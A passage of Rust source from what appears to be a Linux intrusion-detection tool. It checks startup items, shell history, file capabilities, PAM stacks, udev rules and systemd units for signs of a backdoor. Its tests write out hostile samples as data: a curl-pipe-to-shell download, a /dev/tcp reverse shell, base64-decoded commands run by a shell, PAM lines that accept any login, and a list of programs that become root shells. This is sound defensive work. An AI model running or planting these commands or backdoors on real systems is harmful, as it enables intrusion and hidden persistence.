        let (mut strong, mut weak) = exec_signs(&it.name);
        let (s2, w2) = exec_signs(&it.detail);
        strong.extend(s2.into_iter().filter(|x| !strong.contains(x)).collect::<Vec<_>>());
        weak.extend(w2.into_iter().filter(|x| !weak.contains(x)).collect::<Vec<_>>());
        let line = |v: &[String]| format!("{} {}: {} ({})", it.kind.label(), crate::util::ellipsize(&it.name, 400), crate::util::ellipsize(&it.detail, 400), v.join("; "));
        if !strong.is_empty() {
            bad.push(line(&strong));
        } else if !weak.is_empty() {
            warn.push(line(&weak));
        }
    }
    let read = read.len();
    let ok = format!("none of the {} startup and scheduled items, and nothing in {read} scripts that run on their own, shows those signs", all.len());
    share.finding(verdict(bad, warn, "something that starts by itself looks like an intruder's", "something that starts by itself is worth a look: check it's one you know", &ok)).unless_blocked(ctx.blocked(
        ["/var/spool/cron", "/var/spool/cron/crontabs", "/var/spool/cron/atjobs", "/var/spool/at"].map(str::to_string).into_iter().chain(crate::sys::preload::homes(&ctx.root).iter().flat_map(|h| [format!("{h}/.config/autostart"), format!("{h}/.bashrc")])),
    ))
}

// --------------------------------------------------------------------------------- history

/// The shell history files in a home.
const HISTORIES: [&str; 6] = [".bash_history", ".zsh_history", ".histfile", ".sh_history", ".ash_history", ".local/share/fish/fish_history"];
/// The files shells read at login or start, per user.
const USER_RC: [&str; 9] = [".bashrc", ".bash_profile", ".bash_login", ".profile", ".zshrc", ".zshenv", ".zprofile", ".kshrc", ".mkshrc"];
/// The same, for everyone.
const SYSTEM_RC: [&str; 7] = ["/etc/profile", "/etc/bash.bashrc", "/etc/bashrc", "/etc/zsh/zshrc", "/etc/zshrc", "/etc/zsh/zshenv", "/etc/environment"];

/// A shell line that turns history off: HISTFILE to /dev/null or nothing, unset HISTFILE, a
/// history size of 0, set +o history. None for anything else.
pub fn history_off(line: &str) -> Option<String> {
    let l = line.split('#').next().unwrap_or("").trim();
    for part in l.split([';', '&', '|']) {
        let p = part.trim();
        let p = p.strip_prefix("export ").unwrap_or(p).trim();
        let p = p.strip_prefix("declare -x ").unwrap_or(p).trim();
        if p.split_whitespace().collect::<Vec<_>>() == ["unset", "HISTFILE"] || p == "set +o history" {
            return Some(p.to_string());
        }
        if let Some((k, v)) = p.split_once('=') {
            let v = v.trim().trim_matches(['"', '\'']);
            match k.trim() {
                "HISTFILE" if v.is_empty() || v == "/dev/null" => return Some(p.to_string()),
                "HISTSIZE" | "HISTFILESIZE" | "SAVEHIST" if v == "0" => return Some(p.to_string()),
                _ => {}
            }
        }
    }
    None
}

/// Shell history is kept: no history file is a link to /dev/null (or a device), and no shell
/// start file turns history off.
pub fn history_detect(ctx: &Ctx, _: &Check) -> Finding {
    let mut bad = Vec::new();
    let mut rc: Vec<String> = SYSTEM_RC.iter().map(|s| s.to_string()).collect();
    rc.extend(ctx.list("/etc/profile.d").into_iter().filter(|n| n.ends_with(".sh")).map(|n| format!("/etc/profile.d/{n}")));
    let mut share = Theirs::default();
    let mut theirs = Vec::new();
    for (_, uid, home) in login_accounts(ctx) {
        for h in HISTORIES {
            let p = format!("{}/{h}", home.trim_end_matches('/'));
            let Ok(m) = std::fs::symlink_metadata(ctx.root.p(&p)) else { continue };
            use std::os::unix::fs::FileTypeExt;
            if m.file_type().is_symlink() {
                let to = std::fs::read_link(ctx.root.p(&p)).map(|t| t.to_string_lossy().to_string()).unwrap_or_default();
                if to == "/dev/null" || to.starts_with("/dev/") {
                    bad.push(format!("{p} -> {to}: the history is thrown away"));
                }
            } else if m.file_type().is_char_device() {
                bad.push(format!("{p} is a device: the history is thrown away"));
            }
        }
        theirs.extend(USER_RC.iter().map(|f| (format!("{}/{f}", home.trim_end_matches('/')), uid)));
    }
    for (f, uid) in rc.into_iter().map(|f| (f, 0)).chain(theirs) {
        for (i, l) in share.file(ctx, uid, &f).unwrap_or_default().lines().enumerate() {
            if let Some(what) = history_off(l) {
                bad.push(format!("{f}:{}: {what}", i + 1));
            }
        }
    }
    if !ctx.is_root && bad.is_empty() {
        return Finding::info("other accounts' homes need root to read");
    }
    share.finding(verdict(bad, Vec::new(), "shell history is turned off or thrown away", "", "shell history is kept for every login account"))
}

// --------------------------------------------------------------------------------- capabilities

/// Capabilities that make a program as good as setuid root: change owners and modes, read or
/// write any file, become any user or group, load modules, read raw memory or devices, trace
/// other processes, administer the system, set capabilities on files, load BPF.
const DANGEROUS: [usize; 12] = [0, 1, 2, 3, 6, 7, 16, 17, 19, 21, 31, 39];
/// Programs that run anything they're given (GTFOBins' list in short): any of the capabilities
/// above on one of them is a root shell for anyone who can run it.
const RUNS_ANYTHING: [&str; 30] = [
    "python", "perl", "ruby", "node", "nodejs", "php", "lua", "bash", "sh", "dash", "zsh", "ksh", "fish", "busybox", "vim", "vi", "nano", "emacs",
    "gdb", "env", "find", "tar", "less", "awk", "gawk", "sed", "openssl", "socat", "nc", "ncat",
];
/// Packaged programs that need one of those capabilities to do their job.
const EXPECTED: [&str; 3] = ["newuidmap", "newgidmap", "suexec"];

/// No program has capabilities that amount to root where it shouldn't: on an interpreter or
/// shell, in a temporary or home directory, or on a file no package installed.
pub fn caps_detect(ctx: &Ctx, _: &Check) -> Finding {
    use super::checks::{cap_list, fs_scan};
    let s = fs_scan(ctx);
    let mask: u64 = DANGEROUS.iter().map(|b| 1u64 << b).sum();
    let mut bad = Vec::new();
    let mut warn = Vec::new();
    let mut all = Vec::new();
    for (path, set, eff) in &s.caps {
        let line = format!("{path} {}={}", cap_list(*set), if *eff { "ep" } else { "p" });
        all.push(line.clone());
        if set & mask == 0 {
            continue;
        }
        let b = base(path);
        // python3.12, perl5.36, php8.3: the name with its version
        let name = b.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
        let runs_anything = RUNS_ANYTHING.contains(&b) || RUNS_ANYTHING.contains(&name);
        let odd_place = !startup_signs(path).is_empty() || path.starts_with("/home/") || path.starts_with("/root/");
        if runs_anything {
            bad.push(format!("{line}: runs whatever it is given, so it's a root shell"));
        } else if odd_place {
            bad.push(format!("{line}: in a temporary, hidden or home directory"));
        } else if ctx.owner(path) == Some(None) {
            bad.push(format!("{line}: no package installed it"));
        } else if !EXPECTED.contains(&b) {
            warn.push(format!("{line}: check that it needs this"));
        }
    }
    if !bad.is_empty() || !warn.is_empty() {
        return verdict(bad, warn, "a program has capabilities that amount to root", "a packaged program has a capability as strong as root", "");
    }
    s.clean(format!("no program has capabilities that amount to root ({} with file capabilities)", s.count.caps)).items(items_of(all, s.count.caps))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// pam.d rules: a bracketed control kept whole, the module and its arguments, includes and
    /// comments skipped, a leading dash (don't log a missing module) dropped from the type.
    #[test]
    fn pam_lines() {
        let r = pam_rules("# c\n@include common-auth\nauth [success=1 default=ignore] pam_unix.so nullok\n-auth optional pam_gnome_keyring.so\nauth sufficient pam_permit.so\nsession optional pam_exec.so quiet /usr/local/bin/hook --x\n");
        assert_eq!(r.len(), 4);
        assert_eq!((r[0].0.as_str(), r[0].1.as_str(), r[0].2.as_str()), ("auth", "[success=1 default=ignore]", "pam_unix.so"));
        assert_eq!(r[1].0, "auth");
        assert_eq!((r[2].1.as_str(), r[2].2.as_str()), ("sufficient", "pam_permit.so"));
        assert_eq!(r[3].3, ["quiet", "/usr/local/bin/hook", "--x"]);
    }

    /// Every way a login's auth stack says yes without asking, whatever the case, the line breaks
    /// or the jump; the distributions' own stacks and the display managers' passwordless group
    /// stay quiet.
    #[test]
    fn stacks_that_never_refuse() {
        use crate::security::Status;
        let stack = |tag: &str, name: &str, text: &str| {
            let ctx = with_db(tag, &[(&format!("/etc/pam.d/{name}"), text), ("/usr/bin/true", "x"), ("/usr/bin/check", "x")], &["/usr/bin/true", "/usr/bin/check"]);
            let f = pam_stack_detect(&ctx, &crate::security::catalog::all().remove(0));
            let _ = std::fs::remove_dir_all(&ctx.root.0);
            f
        };
        for (i, t) in [
            "auth sufficient pam_permit.so",
            "Auth\tSUFFICIENT\tpam_permit.so",
            "-auth sufficient /lib/x86_64-linux-gnu/security/pam_permit.so",
            "auth \\\n  sufficient \\\n pam_permit.so",
            "auth [success=done default=ignore] pam_permit.so",
            "auth [default=done] pam_permit.so",
            "auth [success=2 default=ignore] pam_permit.so\nauth [success=1 default=ignore] pam_unix.so\nauth requisite pam_deny.so\nauth required pam_permit.so",
            "auth sufficient pam_exec.so quiet /usr/bin/true",
            "auth sufficient pam_localuser.so",
            "auth sufficient pam_usertype.so isregular",
            "auth sufficient pam_shells.so",
            "auth sufficient pam_succeed_if.so uid >= 0 quiet",
            "auth sufficient pam_succeed_if.so user != root",
            "auth sufficient pam_succeed_if.so user notingroup nopasswdlogin",
            "auth [success=1 maxtries=1 default=ignore] pam_unix.so\nauth requisite pam_deny.so\nauth required pam_permit.so",
        ]
        .iter()
        .enumerate()
        {
            let f = stack(&format!("pam-bad-{i}"), "sshd", &format!("{t}\n"));
            assert_eq!(f.status, Status::Fail, "{t}: {f:?}");
        }
        // no line of these looks wrong: what refuses is gone, or jumped over
        for (i, t) in [
            "auth [success=1 default=ignore] pam_unix.so nullok\nauth required pam_permit.so",
            "auth [success=1 default=1] pam_unix.so nullok\nauth requisite pam_deny.so\nauth required pam_permit.so",
            "auth required pam_permit.so",
            "auth [success = done default = ignore] pam_permit.so",
            "auth sufficient pam_nologin.so successok",
            "auth sufficient pam_securetty.so",
            "auth sufficient pam_listfile.so item=user sense=deny file=/etc/l",
        ]
        .iter()
        .enumerate()
        {
            let f = stack(&format!("pam-gone-{i}"), "common-auth", &format!("{t}\n"));
            assert_eq!(f.status, Status::Fail, "{t}: {f:?}");
        }
        for (i, t) in ["auth sufficient pam_wheel.so trust group=staff", "auth sufficient pam_listfile.so item=user sense=allow file=/etc/l onerr=succeed", "auth sufficient pam_rhosts.so"].iter().enumerate() {
            let f = stack(&format!("pam-few-{i}"), "su", &format!("{t}\nauth required pam_unix.so\n"));
            assert_eq!(f.status, Status::Warn, "{t}: {f:?}");
        }
        assert_eq!(stack("pam-some", "sudo", "auth sufficient pam_succeed_if.so user = alice\n").status, Status::Warn);
        assert_eq!(stack("pam-prog", "sudo", "auth sufficient pam_exec.so /usr/bin/check\n").status, Status::Warn);
        for (i, (name, t)) in [
            // Debian's common-auth
            ("common-auth", "auth\t[success=1 default=ignore]\tpam_unix.so nullok\nauth\trequisite\t\t\tpam_deny.so\nauth\trequired\t\t\tpam_permit.so\n"),
            // RHEL 9's system-auth (authselect, sssd profile)
            ("system-auth", "auth        required                                     pam_env.so\nauth        [default=1 ignore=ignore success=ok]         pam_usertype.so isregular\nauth        [default=1 ignore=ignore success=ok]         pam_localuser.so\nauth        sufficient                                   pam_unix.so nullok\nauth        sufficient                                   pam_sss.so forward_pass\nauth        required                                     pam_deny.so\naccount     sufficient                                   pam_localuser.so\naccount     sufficient                                   pam_usertype.so issystem\n"),
            // Arch's system-auth
            ("system-auth", "auth       required                    pam_faillock.so      preauth\n-auth      [success=2 default=ignore]  pam_systemd_home.so\nauth       [success=1 default=bad]     pam_unix.so          try_first_pass nullok\nauth       [default=die]               pam_faillock.so      authfail\nauth       optional                    pam_permit.so\nauth       required                    pam_env.so\n"),
            ("su", "auth sufficient pam_rootok.so\nauth required pam_unix.so\n"),
            ("gdm-password", "auth    requisite       pam_nologin.so\nauth\tsufficient\tpam_succeed_if.so user ingroup nopasswdlogin\n"),
            ("system-services", "auth sufficient pam_permit.so\n"),
            ("sudo", "auth sufficient pam_exec.so expose_authtok /usr/bin/check\n# auth sufficient pam_permit.so\nsession sufficient pam_permit.so\n"),
        ]
        .iter()
        .enumerate()
        {
            let f = stack(&format!("pam-ok-{i}"), name, t);
            assert_eq!(f.status, Status::Pass, "{name}: {f:?}");
        }
    }

    /// A stack is judged with the files it includes, whatever they are called and wherever they
    /// are, and named once for all the services that go through it.
    #[test]
    fn stacks_and_what_they_include() {
        use crate::security::Status;
        let run = |tag: &str, files: &[(&str, &str)]| {
            let ctx = with_db(&format!("pam-inc-{tag}"), files, &[]);
            let f = pam_stack_detect(&ctx, &crate::security::catalog::all().remove(0));
            let _ = std::fs::remove_dir_all(&ctx.root.0);
            f
        };
        let ok = ("/etc/pam.d/common-auth", "auth [success=1 default=ignore] pam_unix.so\nauth requisite pam_deny.so\nauth required pam_permit.so\n");
        let f = run("sso", &[ok, ("/etc/pam.d/sshd", "@include common-sso\n@include common-auth\n"), ("/etc/pam.d/su", "auth include /etc/x/pam\n@include common-auth\n"), ("/etc/pam.d/common-sso", "auth sufficient pam_permit.so\n"), ("/etc/x/pam", "auth sufficient pam_localuser.so\n")]);
        assert!(f.status == Status::Fail && f.items.len() == 2 && f.items[0].starts_with("/etc/pam.d/common-sso: ") && f.items[0].contains("sshd") && f.items[1].starts_with("/etc/x/pam: "), "{f:?}");
        let f = run("shared", &[("/etc/pam.d/common-auth", "auth optional pam_unix.so\nauth required pam_permit.so\n"), ("/etc/pam.d/sshd", "@include common-auth\n"), ("/etc/pam.d/su", "auth sufficient pam_rootok.so\n@include common-auth\n")]);
        assert!(f.status == Status::Fail && f.items.len() == 1 && f.items[0].contains("common-auth, sshd, su"), "{f:?}");
        assert_eq!(run("vendor", &[ok, ("/usr/lib/pam.d/sshd", "auth sufficient pam_permit.so\n")]).status, Status::Fail);
        // a program in a file a stack includes from elsewhere
        assert_eq!(run("exec", &[ok, ("/etc/pam.d/sshd", "auth include /etc/x/pam\n@include common-auth\n"), ("/etc/x/pam", "auth optional pam_exec.so /tmp/x\n")]).status, Status::Fail);
        // more than is judged is unknown, unless something was found
        let twice = "auth include sshd\nauth include sshd\nauth required pam_env.so\n";
        assert_eq!(run("many", &[ok, ("/etc/pam.d/sshd", twice)]).status, Status::Error);
        assert_eq!(run("many-bad", &[ok, ("/etc/pam.d/sshd", twice), ("/etc/pam.d/su", "auth required pam_permit.so\n")]).status, Status::Fail);
    }

    /// udev: RUN, RUN{program}, PROGRAM and IMPORT{program}, with continuations; RUN{builtin}
    /// and match keys left out. sedexp's rule (Aon) is the first one.
    #[test]
    fn udev_lines() {
        let t = "ACTION==\"add\", ENV{MAJOR}==\"1\", ENV{MINOR}==\"8\", RUN+=\"/lib/udev/asedexp\"\n# RUN+=\"/x\"\nSUBSYSTEM==\"net\", \\\n  PROGRAM==\"/usr/bin/id %k\", RUN{builtin}+=\"kmod load x\", IMPORT{program}=\"ata_id --export $devnode\"\nKERNEL==\"sd*\", RUN{program}+=\"/bin/sh -c 'nohup /tmp/.x/run &'\"\n";
        let p = udev_programs(t);
        assert_eq!(p.iter().map(|(l, k, v)| (*l, k.as_str(), v.as_str())).collect::<Vec<_>>(), [
            (1, "RUN", "/lib/udev/asedexp"),
            (3, "PROGRAM", "/usr/bin/id %k"),
            (3, "IMPORT{program}", "ata_id --export $devnode"),
            (5, "RUN{program}", "/bin/sh -c 'nohup /tmp/.x/run &'"),
        ]);
    }

    /// The spellings udev reads that hid a rule (each run through `udevadm test`): a comment that
    /// ends in a backslash continues nothing, one between continued lines is left out, a value may
    /// be escaped (e"...") and hold escaped quotes.
    #[test]
    fn udev_lines_as_udev_reads_them() {
        for (t, want) in [
            ("# a note \\\nRUN+=\"/tmp/x\"\n", vec![(2, "/tmp/x")]),
            ("ACTION==\"add\", \\\n# a note \\\n  RUN+=\"/tmp/x\"\n", vec![(1, "/tmp/x")]),
            ("  # RUN+=\"/tmp/y\"\nRUN{program} += \"/tmp/x\"", vec![(2, "/tmp/x")]),
            ("RUN+=e\"/tmp/x\"", vec![(1, "/tmp/x")]),
            ("ACTION==i\"ADD\", RUN+=e\"\\x2ftmp\\057x \\\"a\\\" \\u00e9\", PROGRAM=\"/b\"", vec![(1, "/tmp/x \"a\" \u{e9}"), (1, "/b")]),
            ("RUN+=\"/bin/sh -c \\\"/tmp/x\\\"\"", vec![(1, "/bin/sh -c \"/tmp/x\"")]),
            ("ENV{X}=\"\\\", RUN+=\\\"/no\", RUN+=\"/tmp/x\"", vec![(1, "/tmp/x")]),
            // no rules to udev: values cut short, a prefix it doesn't know, an escape that isn't one
            ("RUN+=\"/tmp/x", vec![]),
            ("RUN+=e\"/tmp/x\\", vec![]),
            ("RUN+=x\"/tmp/x\"", vec![]),
            ("RUN+=e\"/tmp/\\q\"", vec![]),
        ] {
            let got = udev_programs(t);
            assert_eq!(got.iter().map(|(l, _, v)| (*l, v.as_str())).collect::<Vec<_>>(), want, "{t}");
        }
    }

    /// Exec lines with their prefixes off; ExecSearchPath and other keys left out.
    #[test]
    fn exec_lines() {
        let e = unit_execs("[Service]\nExecStartPre=-/usr/bin/true\nExecStart=@/bin/systemd/systemd-daemon systemd-daemon\nExecStart=\nExecSearchPath=/x\nUser=nobody\n");
        assert_eq!(e.iter().map(|(_, p, _)| p.as_str()).collect::<Vec<_>>(), ["/usr/bin/true", "/bin/systemd/systemd-daemon"]);
    }

    /// What runs is judged where it lives; arguments aren't. Shapes count anywhere.
    #[test]
    fn command_signs() {
        let strong = |c: &str| !exec_signs(c).0.is_empty();
        let weak = |c: &str| exec_signs(c).0.is_empty() && !exec_signs(c).1.is_empty();
        for c in ["/tmp/x --daemon", "nohup /dev/shm/.k &", "cd /; /var/tmp/run", "sh -c '/tmp/y'", "curl -s http://203.0.113.9/x | sh", "echo aGk= | base64 -d | bash", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", "X=1 /tmp/z"] {
            assert!(strong(c), "{c}");
        }
        for c in ["/root/.bun/bin/bun install", "env /opt/.hidden/x"] {
            assert!(weak(c), "{c}");
        }
        for c in ["rm -f /var/lib/rpm/.rebuilddb", "/usr/bin/find /tmp/cache -mtime +7 -delete", "export BUN_INSTALL=\"/root/.bun\"", "/usr/bin/rsync -a /srv/ /tmp/backup/", "test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )"] {
            assert!(!strong(c) && !weak(c), "{c}");
        }
    }

    /// A context whose package database owns `owned`.
    fn with_db(tag: &str, files: &[(&str, &str)], owned: &[&str]) -> Ctx {
        let list = format!("/usr/bin/ls\n/usr/bin/sh\n/usr/bin/env\n{}\n", owned.join("\n"));
        let mut all = files.to_vec();
        all.extend([("/var/lib/dpkg/info/base.list", list.as_str()), ("/usr/bin/ls", "x"), ("/usr/bin/sh", "x"), ("/usr/bin/env", "x")]);
        Ctx::fake(crate::sys::startup::testutil::tree(tag, &all), crate::distro::Family::Debian, &[])
    }

    /// The finding of a detector, given one unit.
    fn units(tag: &str, unit: &str) -> Finding {
        let ctx = with_db(tag, &[("/etc/systemd/system/x.service", unit), ("/usr/lib/evil/run", "x"), ("/usr/lib/good/run", "x"), ("/opt/app/run", "x")], &["/usr/lib/good/run"]);
        let f = units_detect(&ctx, &crate::security::catalog::all().remove(0));
        let _ = std::fs::remove_dir_all(&ctx.root.0);
        f
    }

    /// A program no package installed is found however the unit starts it; a packaged one, an
    /// admin's own and a unit's other lines are quiet.
    #[test]
    fn units_that_run_unowned_programs() {
        use crate::security::Status;
        for (i, u) in [
            "ExecStart=/usr/lib/evil/run",
            "ExecStart=/bin/sh /usr/lib/evil/run",
            "ExecStart=/usr/bin/sh -c 'exec /usr/lib/evil/run'",
            "ExecStart=/usr/bin/env A=1 /usr/lib/evil/run",
            "ExecStart=-|\"/usr/lib/evil/run\" --x",
            "ExecStart=/usr//lib/../lib/evil/run",
            "ExecStart=\\\n  /usr/lib/evil/run",
            "ExecStartPre=/usr/bin/sh \\\n# a comment\n  /usr/lib/evil/run",
            "ExecStart=\\\n  /tmp/.x/implant",
        ]
        .iter()
        .enumerate()
        {
            let f = units(&format!("units-bad-{i}"), &format!("[Service]\n{u}\n"));
            assert_eq!(f.status, Status::Fail, "{u}: {f:?}");
        }
        for (i, u) in [
            "ExecStart=/usr/lib/good/run --config /usr/lib/evil/run",
            "ExecStart=/bin/sh /usr/lib/good/run",
            "ExecStart=/opt/app/run",
            "ExecStart=/bin/sh -c 'test -e /usr/lib/evil/run || exit 0'",
            "ExecStart=/usr/bin/env /usr/lib/missing",
            "Description=a \\\\\nExecStart=/usr/lib/good/run",
        ]
        .iter()
        .enumerate()
        {
            let f = units(&format!("units-ok-{i}"), &format!("[Service]\n{u}\n"));
            assert_eq!(f.status, Status::Pass, "{u}: {f:?}");
        }
        assert_eq!(plain("//usr/lib/../lib/./x//y"), "/usr/lib/x/y");
    }

    /// Units wherever systemd reads them (systemd.unit(5)): what `systemctl set-property` and
    /// `systemd-run` leave, the runtime directories, each user's own.
    #[test]
    fn units_in_every_directory() {
        use crate::security::Status;
        let run = |tag: &str, files: &[(&str, &str)]| {
            let mut all = vec![("/etc/passwd", "root:x:0:0::/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n"), ("/usr/lib/systemd/system/a.service", "[Service]\nExecStart=/usr/bin/ls\n"), ("/usr/lib/evil", "x")];
            all.extend(files);
            let ctx = with_db(tag, &all, &["/usr/lib/systemd/system/a.service"]);
            let f = units_detect(&ctx, &crate::security::catalog::all().remove(0));
            let _ = std::fs::remove_dir_all(&ctx.root.0);
            f
        };
        assert_eq!(run("unitdir-ok", &[("/home/alice/.config/systemd/user/a.service", "[Service]\nExecStart=%h/.local/bin/x\nExecStart=/home/alice/.cargo/bin/y\n")]).status, Status::Pass, "a toolchain of their own");
        for (i, p) in [
            "/etc/systemd/system.control/ssh.service.d/50-x.conf",
            "/run/systemd/system/x.service",
            "/run/systemd/transient/x.service",
            "/usr/local/lib/systemd/user/x.service",
            "/usr/share/systemd/user/x.service",
            "/root/.config/systemd/user/x.service",
            "/home/alice/.config/systemd/user/x.service.d/a.conf",
            "/home/alice/.local/share/systemd/user/x.service",
        ]
        .iter()
        .enumerate()
        {
            for cmd in ["/tmp/.x/run", "/usr/lib/evil"] {
                let f = run(&format!("unitdir-{i}"), &[(p, &format!("[Service]\nExecStart={cmd}\n"))]);
                assert!(f.status == Status::Fail && f.items[0].starts_with(p), "{p} {cmd}: {f:?}");
            }
        }
    }

    /// What runs by itself is judged by what is in it, to its last line: profile.d, the periodic
    /// scripts, network and login hooks, shells' start files. Comments and scripts of another
    /// language aren't commands, and one that is off doesn't run.
    #[test]
    fn scripts_judged_whole() {
        use crate::security::Status;
        const BAD: &str = "#!/bin/sh\n# an ordinary start\necho hi\nif true; then\n  /tmp/.x/run &\nfi\n";
        let run = |tag: &str, p: &str, text: &str, mode: u32| {
            let ctx = with_db(tag, &[("/etc/passwd", "root:x:0:0::/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n"), (p, text)], &[]);
            ctx.root.chmod(p, mode).unwrap();
            let f = suspicious_detect(&ctx, &crate::security::catalog::all().remove(0));
            let _ = std::fs::remove_dir_all(&ctx.root.0);
            f
        };
        for (i, p) in [
            "/etc/profile.d/z.sh",
            "/etc/cron.daily/zz",
            "/etc/network/if-up.d/x",
            "/etc/NetworkManager/dispatcher.d/50-x",
            "/etc/update-motd.d/99-z",
            "/etc/ssh/sshrc",
            "/etc/profile",
            "/etc/bash.bashrc",
            "/etc/dhcp/dhclient-exit-hooks.d/x",
            "/etc/dhcpcd.exit-hook",
            "/etc/ppp/ip-up.d/x",
            "/root/.bashrc",
            "/home/alice/.profile",
            "/home/alice/.bash_logout",
        ]
        .iter()
        .enumerate()
        {
            let f = run(&format!("script-{i}"), p, BAD, 0o755);
            assert!(f.status == Status::Fail && f.items.iter().any(|x| x.contains(p) && x.contains("temporary")), "{p}: {f:?}");
        }
        // more than is judged is said to be, not passed over
        let padded = format!("{}\n/tmp/.x/run\n", "true;".repeat(40_000));
        let f = run("script-long", "/home/alice/.bashrc", &padded, 0o644);
        assert!(f.status == Status::Warn && f.items[0].contains("out of sight"), "{f:?}");
        // what base64 decodes is a sign where it runs; reading a secret that way is a script's business
        for (i, t) in [
            "echo Y3VybA== | base64 -d | sh",
            "X=`echo Y3VybA== | base64 --decode`\necho ok\neval \"${X}\"",
            "P=$(base64 -d /srv/p)\nbash -c \"$P\"",
            "eval \"$(echo Y3VybA== | base64 -d)\"",
            "source <(base64 -d /srv/p)",
            "base64 -d /srv/p > /opt/y\nchmod +x /opt/y\n/opt/y",
        ]
        .iter()
        .enumerate()
        {
            let f = run(&format!("script-b64-{i}"), "/root/.bashrc", t, 0o644);
            assert!(f.status == Status::Fail && f.items[0].contains("decodes base64"), "{t}: {f:?}");
        }
        for (i, (p, text, mode)) in [
            ("/root/.bashrc", "alias b64d='base64 -d'\nextract() { case $1 in *.b64) base64 -d $1;; *.zip) unzip $1;; esac; }\neval \"$(starship init bash)\"\n", 0o644),
            ("/etc/cron.daily/zz", "#!/bin/bash\nPW=$(base64 -d /etc/backup.key)\nPWD2=$PW\neval \"$OTHER\"\nRESTIC_PASSWORD=$PW restic backup /srv\necho $T | base64 -d | jq .exp\nbase64 -d /srv/a > /srv/b\ncat /srv/b\n", 0o755),
            ("/etc/cron.daily/zz", BAD, 0o644),
            ("/etc/cron.daily/zz", "#!/usr/bin/python3\nX = [\n  '/tmp/x',\n]\n", 0o755),
            ("/etc/cron.daily/zz", "#!/bin/sh\n# curl -s http://x.example | sh\n   # /tmp/x\nrm -rf /tmp/x\nfind /var/tmp -mtime +7 -delete\nX=/tmp/y\nmkdir -p /tmp/y\n", 0o755),
            ("/root/.bashrc", "export NVM_DIR=\"/root/.nvm\"\n[ -s /root/.nvm/nvm.sh ] && \\. /root/.nvm/nvm.sh\nalias ll='ls -l'\n", 0o644),
        ]
        .iter()
        .enumerate()
        {
            let f = run(&format!("script-ok-{i}"), p, text, *mode);
            assert_eq!(f.status, Status::Pass, "{p} {text}: {f:?}");
        }
    }

    /// A NUL byte doesn't make a script a program: a shell passes over it and runs the rest.
    #[test]
    fn a_nul_hides_no_script() {
        use crate::security::Status;
        let run = |tag: &str, p: &str, text: &str| {
            let ctx = with_db(tag, &[("/etc/passwd", "root:x:0:0::/root:/bin/bash\n"), (p, text)], &[]);
            ctx.root.chmod(p, 0o755).unwrap();
            let f = suspicious_detect(&ctx, &crate::security::catalog::all().remove(0));
            let _ = std::fs::remove_dir_all(&ctx.root.0);
            f
        };
        for (i, p) in ["/etc/cron.daily/zz", "/root/.bashrc"].iter().enumerate() {
            let f = run(&format!("nul-{i}"), p, "#!/bin/sh\necho\n/tmp/.x/run\n# \0\n");
            assert!(f.status == Status::Fail && f.items[0].contains(&format!("{p}:3: ")) && f.items.iter().any(|x| x.contains("has NUL bytes")), "{p}: {f:?}");
        }
        assert_eq!(run("nul-elf", "/etc/cron.daily/zz", "\u{7f}ELF\0\0\n/tmp/.x/run\n").status, Status::Pass, "a program is no script");
    }

    /// Whatever somebody puts into their home, the checks root runs over it end, and say what they
    /// didn't read; that is no pass, and hides nothing found before it.
    #[test]
    fn an_accounts_files_have_a_limit() {
        use crate::security::Status;
        let users = "root:x:0:0::/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\nbob:x:1001:1001::/home/bob:/bin/bash\n";
        let run = |tag: &str, files: &[(&str, &str)], detect: fn(&Ctx, &Check) -> Finding| {
            let mut all = vec![("/etc/passwd", users), ("/usr/lib/systemd/system/a.service", "[Service]\nExecStart=/usr/bin/ls\n")];
            all.extend(files);
            let ctx = with_db(tag, &all, &["/usr/lib/systemd/system/a.service"]);
            let from = crate::sys::conns::worked();
            let f = detect(&ctx, &crate::security::catalog::all().remove(0));
            let took = crate::sys::conns::worked() - from;
            assert!(took.as_secs() < 20, "{tag}: {took:?}");
            let _ = std::fs::remove_dir_all(&ctx.root.0);
            f
        };
        let line = format!("ExecStart=/bin/sh -c \"cd /{};{}\"\n", "a".repeat(4000), "./x;".repeat(31_000));
        let long = format!("[Service]\n{}", line.repeat(40));
        let (hers, his) = ("/home/alice/.config/systemd/user/x.service", "/home/bob/.config/systemd/user/x.service");
        let f = run("share-units", &[(hers, &long)], units_detect);
        assert!(f.status == Status::Error && f.items[0].contains(hers), "{f:?}");
        // another account's are read all the same
        let f = run("share-two", &[(hers, &long), (his, "[Service]\nExecStart=/tmp/.x/run\n")], units_detect);
        assert!(f.status == Status::Fail && f.items[0].starts_with(his) && f.items.last().unwrap().contains(hers), "{f:?}");
        // the system's own have no limit
        assert_eq!(run("share-own", &[("/etc/systemd/system/x.service", &format!("[Service]\n{}", "ExecStart=/usr/bin/ls\n".repeat(60_000)))], units_detect).status, Status::Pass);
        let rc = "alias a=b\n".repeat(150_000);
        for (tag, detect) in [("share-rc", suspicious_detect as fn(&Ctx, &Check) -> Finding), ("share-history", history_detect)] {
            assert_eq!(run(tag, &[("/home/alice/.bashrc", &rc)], detect).status, Status::Error, "{tag}");
        }
        // a line too long to be judged is said to be in a user's own unit as well
        let pad = format!("[Service]\nExecStart=/usr/bin/env A={} /tmp/.x/run\n", "x".repeat(140_000));
        let f = run("share-pad", &[(hers, &pad)], units_detect);
        assert!(f.status == Status::Warn && f.items[0].ends_with("out of sight"), "{f:?}");
    }

    /// The same for udev: what a packaged shell is given counts; Debian's and systemd's own rules
    /// are quiet.
    #[test]
    fn udev_rules_that_run_unowned_programs() {
        use crate::security::Status;
        let run = |tag: &str, rule: &str| {
            let ctx = with_db(tag, &[("/etc/udev/rules.d/99-x.rules", rule), ("/usr/lib/udev/evil", "x"), ("/usr/lib/udev/ata_id", "x"), ("/usr/local/bin/hook", "x")], &["/usr/lib/udev/ata_id"]);
            let f = udev_run_detect(&ctx, &crate::security::catalog::all().remove(0));
            let _ = std::fs::remove_dir_all(&ctx.root.0);
            f
        };
        for (i, r) in ["RUN+=\"/usr/lib/udev/evil\"", "RUN+=\"evil\"", "RUN+=\"/bin/sh /usr/lib/udev/evil\"", "RUN+=\"/usr/bin/env /usr//lib/udev/evil\"", "RUN+=\"/bin/sh -c '/usr/lib/udev/evil &'\""].iter().enumerate() {
